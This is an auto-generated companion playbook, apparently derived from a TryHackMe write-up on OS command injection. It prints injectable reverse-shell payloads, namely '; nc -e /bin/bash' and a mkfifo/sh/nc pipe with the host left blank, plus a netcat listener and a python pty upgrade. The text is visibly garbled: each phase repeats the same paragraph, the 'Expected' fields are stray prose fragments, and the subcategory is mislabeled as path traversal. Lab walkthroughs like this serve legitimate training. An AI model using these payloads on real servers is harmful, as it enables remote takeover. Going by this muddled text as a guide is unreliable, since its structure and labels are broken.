# Injection (OS Command Injection)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EDDEE81BB595BACD`
> Repository: GohEeEn/TryHackMe-Write-Up
> Original path: Injection/README.md
> Source: https://github.com/GohEeEn/TryHackMe-Write-Up/blob/7cdb35f8e325d6bab1fec3912b81348ce6f0aebc/Injection/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

It occurs when server-side code like PHP in a web application makes a *system call on the hosting machine* It is a web vulnerability that allows commands to be executed on the web application/site without proper sanization The consequence can be light as reading files, but also can be worse as spawning a reverse shell on the web server (eg. ; nc -e /bin/bash)

## Concept

It occurs when server-side code like PHP in a web application makes a *system call on the hosting machine* It is a web vulnerability that allows commands to be executed on the web application/site without proper sanization The consequence can be light as reading files, but also can be worse as spawning a reverse shell on the web server (eg. ; nc -e /bin/bash)

## Objective

Reproduce the documented solution for Injection (OS Command Injection) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- [Task 5] Get The Flag
- [Task 5] Get The Flag (command 2)
- [Task 5] Get The Flag (command 3)

## Tools

netcat, python, file

## Phases

### flag_recovery: [Task 5] Get The Flag

By using netcat to listen to the OS command output, first we have to initiate a nc listener on the given port with local terminal : For the command above : Option | Description n | numeric-only IP addresses, no DNS l | Enable listen mode, for inbound connects p port | Local port number to work on v | Enable verbose mode, that has responsive message as the output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server,

```bash
nc  -nlvp  # eg. 1234
```

**Expected:** output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server, Command mkfifo is used to create a FIFO special file with pathname, which it is similar to a pipe.

### flag_recovery: [Task 5] Get The Flag (command 2)

By using netcat to listen to the OS command output, first we have to initiate a nc listener on the given port with local terminal : For the command above : Option | Description n | numeric-only IP addresses, no DNS l | Enable listen mode, for inbound connects p port | Local port number to work on v | Enable verbose mode, that has responsive message as the output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server,

```bash
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1 | nc   >/tmp/f
```

**Expected:** output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server, Command mkfifo is used to create a FIFO special file with pathname, which it is similar to a pipe.

### flag_recovery: [Task 5] Get The Flag (command 3)

By using netcat to listen to the OS command output, first we have to initiate a nc listener on the given port with local terminal : For the command above : Option | Description n | numeric-only IP addresses, no DNS l | Enable listen mode, for inbound connects p port | Local port number to work on v | Enable verbose mode, that has responsive message as the output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server,

```python
python -c 'import pty; pty.spawn("/bin/bash")'
```

**Expected:** output when certain works are done Make sure the port number applied isn't in used (Reference) To establish a reverse shell on the web server, Command mkfifo is used to create a FIFO special file with pathname, which it is similar to a pipe.

## Source

- Repository: `GohEeEn/TryHackMe-Write-Up`
- Path: `Injection/README.md`
- Commit: `7cdb35f8e325d6bab1fec3912b81348ce6f0aebc`
- URL: https://github.com/GohEeEn/TryHackMe-Write-Up/blob/7cdb35f8e325d6bab1fec3912b81348ce6f0aebc/Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
